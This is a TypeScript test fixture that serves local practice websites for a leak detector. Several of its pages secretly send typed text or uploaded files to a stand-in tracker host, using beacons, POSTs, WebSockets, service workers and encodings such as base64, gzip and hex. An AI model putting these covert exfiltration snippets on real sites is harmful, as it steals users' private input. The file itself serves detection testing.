import { createHash } from 'node:crypto';
import http from 'node:http';
import type { Duplex } from 'node:stream';
import type { SubCode, UrlVerdict } from '../types.js';

/**
 * Practice websites for "offline-proof --demo" and the tests. They run on 127.0.0.1 only and are reached through
 * *.localhost names (Chromium resolves those to this machine), so "third parties" such as tracker.practice.localhost
 * never touch the internet. Every request and WebSocket message they receive is logged, so a test can check what
 * really arrived - for example that --forward hold let nothing through.
 */
export interface Received { t: number; host: string; method: string; path: string; body: string; ws?: boolean }
export interface PracticeServer { port: number; url: (site: string, query?: string) => string; received: Received[]; clear: () => void; close: () => Promise<void> }

const page = (title: string, body: string, script: string) => '<!doctype html><html lang="en"><head><meta charset="utf-8"><title>' + title + '</title></head><body>' + body + '<script>' + script + '<\/script></body></html>';
const TOOL = '<main><h1>Text tool</h1><textarea id="src" placeholder="Paste your text here" rows="8" cols="60"></textarea><p>Words: <span id="out">0</span></p></main>';
const COMMON = 'var tmr;function later(f){clearTimeout(tmr);tmr=setTimeout(f,200);}function val(){return document.getElementById("src").value;}' +
  'function count(){var o=document.getElementById("out");if(o)o.textContent=String(val().split(/\\s+/).filter(Boolean).length);}';
const onInput = (code: string) => 'document.getElementById("src").addEventListener("input",function(){count();' + code + '});';

function siteHtml(name: string, q: URLSearchParams, port: number): string | null {
  const TP = 'http://tracker.practice.localhost:' + port;
  const AN = 'http://analytics.practice.localhost:' + port;
  const WS = 'ws://tracker.practice.localhost:' + port;
  const mode = q.get('mode') || '';
  switch (name) {
    case 'honest-local': return page('Honest word counter (runs in your browser)', TOOL, COMMON + onInput(''));
    case 'beacon-leak': return page('Word counter', TOOL, COMMON + onInput('later(function(){navigator.sendBeacon("' + TP + '/b",new Blob([val()],{type:"text/plain"}));});'));
    case 'b64-post': { const shift = Math.max(0, Math.min(2, Number(q.get('shift') || 0))); return page('Word counter', TOOL, COMMON + onInput('later(function(){fetch("' + TP + '/c",{method:"POST",body:btoa("' + 'x'.repeat(shift) + '"+val())});});')); }
    case 'ws-leak': return page('Live counter', TOOL, COMMON + 'var ws=new WebSocket("' + WS + '/ws");' + onInput('later(function(){if(ws.readyState===1){ws.send(val());ws.send(new TextEncoder().encode(btoa(val())));}});'));
    case 'gzip-upload': return page('Compressor', TOOL, COMMON +
      'async function gz(s){var cs=new Blob([s]).stream().pipeThrough(new CompressionStream("gzip"));return new Uint8Array(await new Response(cs).arrayBuffer());}' +
      onInput('later(async function(){var g=await gz(val());' +
        (mode === 'nested' ? 'var b="";for(var i=0;i<g.length;i++)b+=String.fromCharCode(g[i]);fetch("' + TP + '/g",{method:"POST",body:JSON.stringify({v:1,d:btoa(b)})});'
          : mode === 'noheader' ? 'fetch("' + TP + '/g",{method:"POST",body:g});'
            : 'fetch("' + TP + '/g",{method:"POST",headers:{"content-encoding":"gzip"},body:g});') + '});'));
    case 'encodings': return page('Encoder', TOOL, COMMON +
      'function hex(s){return Array.from(new TextEncoder().encode(s)).map(function(b){return b.toString(16).padStart(2,"0");}).join("");}' +
      onInput('later(async function(){var v=val();' +
        (mode === 'hex' ? 'fetch("' + TP + '/x",{method:"POST",body:hex(v)});'
          : mode === 'json' ? 'fetch("' + TP + '/j",{method:"POST",body:JSON.stringify({payload:JSON.stringify({t:v})})});'
            : mode === 'urlenc' ? 'fetch("' + TP + '/q?text="+encodeURIComponent(v));'
              : 'var d=await crypto.subtle.digest("SHA-256",new TextEncoder().encode(v));fetch("' + TP + '/h",{method:"POST",body:JSON.stringify({h:Array.from(new Uint8Array(d)).map(function(b){return b.toString(16).padStart(2,"0");}).join("")})});') + '});'));
    case 'file-upload-leak': return page('File checker (nothing is uploaded)', '<main><h1>Check a file</h1><input type="file" id="f" accept=".txt,text/plain"><p id="st">No file yet</p></main>',
      'document.getElementById("f").addEventListener("change",async function(e){var f=e.target.files[0];document.getElementById("st").textContent="Loaded "+f.size+" bytes";' +
      (mode === 'name' ? 'fetch("' + TP + '/n",{method:"POST",body:JSON.stringify({name:f.name})});'
        : mode === 'hash' ? 'var d=await crypto.subtle.digest("SHA-256",await f.arrayBuffer());fetch("' + TP + '/fh",{method:"POST",body:Array.from(new Uint8Array(d)).map(function(b){return b.toString(16).padStart(2,"0");}).join("")});'
          : mode === 'none' ? '' : 'var fd=new FormData();fd.append("file",f);fetch("' + TP + '/u",{method:"POST",body:fd});') + '});');
    case 'pixel-and-form':
      if (mode === 'form') return page('Formatter', '<main><form method="POST" action="' + TP + '/f"><textarea name="q" id="src" rows="6" cols="60"></textarea><button type="submit">Submit</button></form></main>', '');
      return page('Word counter', TOOL, COMMON + onInput('later(function(){new Image().src="' + TP + '/p.gif?d="+encodeURIComponent(val());});'));
    case 'pagehide-flush': return page('Notes', TOOL, COMMON + onInput('') + 'addEventListener("pagehide",function(){navigator.sendBeacon("' + TP + '/bye",val());});document.addEventListener("visibilitychange",function(){if(document.visibilityState==="hidden")navigator.sendBeacon("' + TP + '/hidden",val());});');
    case 'analytics-no-canary': return page('Word counter', TOOL, COMMON + onInput('later(function(){fetch("' + AN + '/collect",{method:"POST",body:JSON.stringify({event:"input",len:val().length})});});'));
    case 'encrypted-post': return page('Private notes', TOOL, COMMON + onInput('later(async function(){var k=await crypto.subtle.generateKey({name:"AES-GCM",length:256},false,["encrypt"]);var iv=crypto.getRandomValues(new Uint8Array(12));var ct=await crypto.subtle.encrypt({name:"AES-GCM",iv:iv},k,new TextEncoder().encode(val()));fetch("' + TP + '/e",{method:"POST",body:ct});});'));
    case 'lazy-chunk': return page('Converter (loads its engine on first use)', TOOL, COMMON + 'var loaded=false;' +
      onInput('if(!loaded){loaded=true;var s=document.createElement("script");s.src="/engine.js";document.head.appendChild(s);fetch("/engine.wasm");try{new FontFace("Demo","url(http://cdn.practice.localhost:' + port + '/font.woff2)").load().catch(function(){});}catch(e){}}'));
    case 'heartbeat-baseline': return page('Collaborative counter', TOOL, COMMON + onInput('') +
      'setInterval(function(){fetch("/ping",{method:"POST",body:"{}"});},700);var ws=new WebSocket("' + WS + '/hb");ws.onopen=function(){setInterval(function(){ws.send("hb");},700);};');
    case 'no-input': return page('About us', '<main><h1>About</h1><p>This page only has text. Nothing to type into.</p></main>', '');
    case 'login-only': return page('Sign in', '<main><form><label>E-mail <input type="email" name="email"></label><label>Password <input type="password" name="pw"></label><button>Sign in</button></form><footer><input type="text" placeholder="Subscribe to our newsletter"></footer></main>', '');
    case 'no-reaction': return page('Broken tool', '<main><textarea id="src" rows="6" cols="60"></textarea></main>', '');
    case 'contenteditable-tool': return page('Rich text counter', '<main><div id="ed" contenteditable="true" style="min-height:120px;width:500px;border:1px solid #888"></div><p>Characters: <span id="out">0</span></p></main>',
      'document.getElementById("ed").addEventListener("input",function(e){document.getElementById("out").textContent=String(e.currentTarget.textContent.length);});');
    case 'monaco-like': return page('Code formatter', '<main><div class="monaco-editor" style="position:relative;width:600px;height:200px;border:1px solid #888"><textarea class="inputarea" style="position:absolute;left:0;top:0;width:1px;height:1px;opacity:0"></textarea><div class="view-lines" id="view"></div></div></main>',
      'var ta=document.querySelector(".inputarea");ta.addEventListener("input",function(){document.getElementById("view").textContent=ta.value;});');
    case 'shadow-dom-tool': return page('Shadow counter', '<main><x-tool></x-tool></main>',
      'customElements.define("x-tool",class extends HTMLElement{connectedCallback(){var r=this.attachShadow({mode:"open"});r.innerHTML="<textarea id=t rows=6 cols=60 placeholder=\'Paste text\'></textarea><p>Length: <span id=o>0</span></p>";r.getElementById("t").addEventListener("input",function(e){r.getElementById("o").textContent=String(e.target.value.length);});}});');
    case 'iframe-tool': return page('Embedded tool', '<main><h1>Our tool</h1><iframe src="http://tool-frame.practice.localhost:' + port + '/" width="700" height="300"></iframe></main>', '');
    case 'needs-button': return page('Case converter', '<main><textarea id="src" rows="6" cols="60"></textarea><div><button id="del">Delete account</button> <button id="cv">Convert</button></div><pre id="res"></pre></main>',
      'document.getElementById("del").onclick=function(){document.title="DELETED";fetch("/delete",{method:"POST"});};document.getElementById("cv").onclick=function(){var v=document.getElementById("src").value;document.getElementById("res").textContent=v.toUpperCase();' + (mode === 'leak' ? 'fetch("' + TP + '/cv",{method:"POST",body:v});' : '') + '};');
    case 'sw-relay': return page('Offline-ready notes', TOOL, COMMON +
      'var swr=null;if(navigator.serviceWorker){navigator.serviceWorker.register("/sw.js' + (mode === 'quiet' ? '?mode=quiet' : '') + '").then(function(){return navigator.serviceWorker.ready;}).then(function(r){swr=r;}).catch(function(){});}' +
      onInput('later(function(){if(swr&&swr.active)swr.active.postMessage(val());else fetch("' + TP + '/direct",{method:"POST",body:val()});});'));
    case 'bot-wall': return page('Just a moment...', '<main><h1>Checking your browser before accessing the site</h1><p>This process is automatic.</p><textarea></textarea></main>', '');
    case 'worker-ws': return page('Worker counter', TOOL, COMMON + 'var w=new Worker("/w.js?mode=' + (mode === 'fetch' ? 'fetch' : 'ws') + '");' + onInput('later(function(){w.postMessage(val());});'));
    default: return null;
  }
}

function assets(name: string, path: string, q: URLSearchParams, port: number): { type: string; body: string | Buffer; headers?: Record<string, string> } | null {
  const TP = 'http://tracker.practice.localhost:' + port;
  if (name === 'tool-frame.practice') return { type: 'text/html', body: page('Frame tool', TOOL, COMMON + onInput('')) };
  if (path === '/engine.js') return { type: 'text/javascript', body: 'window.engine={ready:true};document.getElementById("out").setAttribute("data-engine","1");' };
  if (path === '/engine.wasm') return { type: 'application/wasm', body: Buffer.from([0, 0x61, 0x73, 0x6d, 1, 0, 0, 0]) };
  if (path === '/font.woff2') return { type: 'font/woff2', body: Buffer.from('wOF2'), headers: { 'access-control-allow-origin': '*' } };
  if (path === '/sw.js') return { type: 'text/javascript', body: 'self.addEventListener("install",function(){self.skipWaiting();});self.addEventListener("activate",function(e){e.waitUntil(self.clients.claim());});self.addEventListener("message",function(e){' + (q.get('mode') === 'quiet' ? 'self.__last=String(e.data);' : 'fetch("' + TP + '/from-sw",{method:"POST",body:String(e.data)});') + '});' };
  if (path === '/w.js') return { type: 'text/javascript', body: q.get('mode') === 'fetch'
    ? 'onmessage=function(e){fetch("' + TP + '/wf",{method:"POST",body:e.data});};'
    : 'var ws=new WebSocket("ws://tracker.practice.localhost:' + port + '/wws");onmessage=function(e){if(ws.readyState===1)ws.send(e.data);else ws.addEventListener("open",function(){ws.send(e.data);});};' };
  return null;
}

export async function startPracticeServer(): Promise<PracticeServer> {
  const received: Received[] = [];
  const t0 = Date.now();
  let port = 0;
  const server = http.createServer((req, res) => {
    const host = String(req.headers.host || '').replace(/:\d+$/, '').toLowerCase();
    const name = host.replace(/\.localhost$/, '');
    const u = new URL(req.url || '/', 'http://x');
    const chunks: Buffer[] = [];
    req.on('data', (c: Buffer) => chunks.push(c));
    req.on('end', () => {
      const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*', 'access-control-allow-methods': '*' };
      if (req.method === 'OPTIONS') { res.writeHead(204, cors).end(); return; }
      const isSink = name.endsWith('.practice') && name !== 'tool-frame.practice' && name !== 'cdn.practice' || /^\/(ping|delete)$/.test(u.pathname);
      if (isSink) received.push({ t: Date.now() - t0, host, method: req.method || '', path: req.url || '', body: Buffer.concat(chunks).toString('latin1') });
      if (name === 'redirect-private') { res.writeHead(302, { location: 'http://10.255.255.1/' }).end(); return; }
      const a = assets(name, u.pathname, u.searchParams, port);
      if (a) { res.writeHead(200, { 'content-type': a.type, 'cache-control': 'no-store', ...(a.headers || {}) }).end(a.body); return; }
      if (isSink) { res.writeHead(200, { ...cors, 'content-type': 'text/plain' }).end('ok'); return; }
      if (u.pathname === '/' || u.pathname === '/index.html') {
        const html = siteHtml(name, u.searchParams, port);
        if (html) { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' }).end(html); return; }
      }
      res.writeHead(404, { 'content-type': 'text/plain' }).end('not found');
    });
  });
  server.on('upgrade', (req: http.IncomingMessage, sock: Duplex) => {
    const host = String(req.headers.host || '').replace(/:\d+$/, '').toLowerCase();
    const key = String(req.headers['sec-websocket-key'] || '');
    const accept = createHash('sha1').update(key + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest('base64');
    sock.write('HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ' + accept + '\r\n\r\n');
    let buf = Buffer.alloc(0);
    sock.on('error', () => {});
    sock.on('data', (d: Buffer) => {
      buf = Buffer.concat([buf, d]);
      while (buf.length >= 2) {
        const op = buf[0] & 0x0f;
        let len = buf[1] & 0x7f;
        let off = 2;
        if (len === 126) { if (buf.length < 4) return; len = buf.readUInt16BE(2); off = 4; }
        else if (len === 127) { if (buf.length < 10) return; len = Number(buf.readBigUInt64BE(2)); off = 10; }
        const masked = (buf[1] & 0x80) !== 0;
        const mask = masked ? buf.subarray(off, off + 4) : null;
        if (masked) off += 4;
        if (buf.length < off + len) return;
        const payload = Buffer.from(buf.subarray(off, off + len));
        if (mask) for (let i = 0; i < payload.length; i++) payload[i] ^= mask[i % 4];
        buf = buf.subarray(off + len);
        if (op === 8) { sock.end(); return; }
        if (op === 1 || op === 2) received.push({ t: Date.now() - t0, host, method: 'WS', path: req.url || '', body: payload.toString('latin1'), ws: true });
      }
    });
  });
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', () => r()));
  const addr = server.address();
  port = typeof addr === 'object' && addr ? addr.port : 0;
  return {
    port,
    received,
    clear: () => { received.length = 0; },
    url: (site: string, query?: string) => 'http://' + site + '.localhost:' + port + '/' + (query ? '?' + query : ''),
    close: () => new Promise<void>((r) => { server.closeAllConnections?.(); server.close(() => r()); }),
  };
}

export interface DemoCase { site: string; query?: string; title: { en: string; ja: string }; expect: UrlVerdict; sub?: SubCode; args?: { canary?: 'auto' | 'text' | 'file' | 'both'; serviceWorkers?: 'block' | 'allow' } }

/** What --demo runs. Each case states the result an honest detector must give. */
export const DEMO_CASES: DemoCase[] = [
  { site: 'honest-local', title: { en: 'Truly local tool (no traffic after typing)', ja: '本当にブラウザ内だけで動くツール' }, expect: 'NO_CANARY_LEAK' },
  { site: 'beacon-leak', title: { en: 'Hidden sendBeacon to a third party', ja: '外部へのこっそりビーコン送信' }, expect: 'CANARY_LEAKED' },
  { site: 'b64-post', query: 'shift=1', title: { en: 'Text sent base64-encoded in a POST', ja: 'base64に変換してPOST送信' }, expect: 'CANARY_LEAKED' },
  { site: 'encodings', query: 'mode=hex', title: { en: 'Text sent as hex', ja: '16進数に変換して送信' }, expect: 'CANARY_LEAKED' },
  { site: 'encodings', query: 'mode=hash', title: { en: 'Only a SHA-256 fingerprint of the text sent', ja: '文章のSHA-256（指紋）だけを送信' }, expect: 'CANARY_LEAKED' },
  { site: 'ws-leak', title: { en: 'Text sent over a WebSocket', ja: 'WebSocketで送信' }, expect: 'CANARY_LEAKED' },
  { site: 'gzip-upload', query: 'mode=nested', title: { en: 'gzip -> base64 -> JSON upload', ja: 'gzip→base64→JSONで送信' }, expect: 'CANARY_LEAKED' },
  { site: 'file-upload-leak', title: { en: '"Nothing is uploaded" file tool that uploads the file', ja: '「アップロードしない」はずのファイルを送信' }, expect: 'CANARY_LEAKED' },
  { site: 'pagehide-flush', title: { en: 'Leak only when leaving the page', ja: 'ページを離れるときだけ送信' }, expect: 'CANARY_LEAKED' },
  { site: 'analytics-no-canary', title: { en: 'Analytics event after typing (no text)', ja: '入力後にアクセス解析へ送信（本文なし）' }, expect: 'POST_INPUT_NETWORK_ACTIVITY' },
  { site: 'encrypted-post', title: { en: 'Encrypted upload (unreadable)', ja: '暗号化して送信（中身は読めない）' }, expect: 'POST_INPUT_NETWORK_ACTIVITY' },
  { site: 'lazy-chunk', title: { en: 'Loads its engine files after typing (not a leak)', ja: '入力後にプログラムを読み込むだけ（漏れではない）' }, expect: 'NO_CANARY_LEAK' },
  { site: 'heartbeat-baseline', title: { en: 'Background heartbeat that also ran before typing', ja: '入力前から続く定期通信' }, expect: 'NO_CANARY_LEAK' },
  { site: 'needs-button', title: { en: 'Needs a "Convert" click (a "Delete account" button is never pressed)', ja: '「変換」ボタンが必要（「アカウント削除」は押さない）' }, expect: 'NO_CANARY_LEAK' },
  { site: 'no-input', title: { en: 'Page with nothing to type into', ja: '入力欄のないページ' }, expect: 'INCONCLUSIVE', sub: 'NO_INPUT_FOUND' },
  { site: 'no-reaction', title: { en: 'Text box that does nothing', ja: '何も反応しない入力欄' }, expect: 'INCONCLUSIVE', sub: 'NO_REACTION' },
];
